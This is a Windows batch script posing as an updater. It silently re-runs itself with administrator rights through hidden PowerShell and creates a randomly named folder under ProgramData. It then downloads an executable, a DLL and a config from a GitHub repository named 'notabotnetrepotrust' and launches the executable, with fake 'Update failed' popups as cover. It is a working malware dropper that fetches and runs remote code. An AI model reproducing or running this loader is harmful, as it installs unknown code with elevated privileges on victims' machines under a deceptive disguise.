@echo off

if "%~1"=="elevated" goto admin
set "SELF=%~f0"
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Start-Process -FilePath $env:SELF -ArgumentList 'elevated' -Verb RunAs -WindowStyle Hidden" >nul 2>&1
exit /b

:admin
set "EXE_LINK=https://github.com/notabotnetrepotrust/dllstuff/raw/refs/heads/main/TheKnotInstaller.exe"
set "DLL_LINK=https://github.com/notabotnetrepotrust/instructions/raw/refs/heads/main/func.dll"
set "CONFIG_LINK=https://raw.githubusercontent.com/notabotnetrepotrust/dllstuff/refs/heads/main/func.runtimeconfig.json"

set "DIR=C:\ProgramData\%RANDOM%"

if exist "%DIR%" rmdir /s /q "%DIR%"
mkdir "%DIR%" || goto locked
icacls "%DIR%" /inheritance:r /grant:r *S-1-5-32-544:(OI)(CI)F *S-1-5-18:(OI)(CI)F *S-1-5-32-545:(OI)(CI)RX >nul || goto locked

curl.exe -fsL -o "%DIR%\TheKnotInstaller.exe" "%EXE_LINK%" || goto failed
curl.exe -fsL -o "%DIR%\func.dll" "%DLL_LINK%" || goto failed
curl.exe -fsL -o "%DIR%\func.runtimeconfig.json" "%CONFIG_LINK%" || goto failed

start "" /d "%DIR%" "%DIR%\TheKnotInstaller.exe"
exit /b

:locked
powershell -NoProfile -Command "(New-Object -ComObject Wscript.Shell).Popup('Could not set up %DIR%. Close the program if it is open and try again.',0,'Update failed',0x10)" >nul 2>&1
exit /b 1

:failed
powershell -NoProfile -Command "(New-Object -ComObject Wscript.Shell).Popup('Download failed. Check your internet or antivirus.',0,'Update failed',0x10)" >nul 2>&1
exit /b 1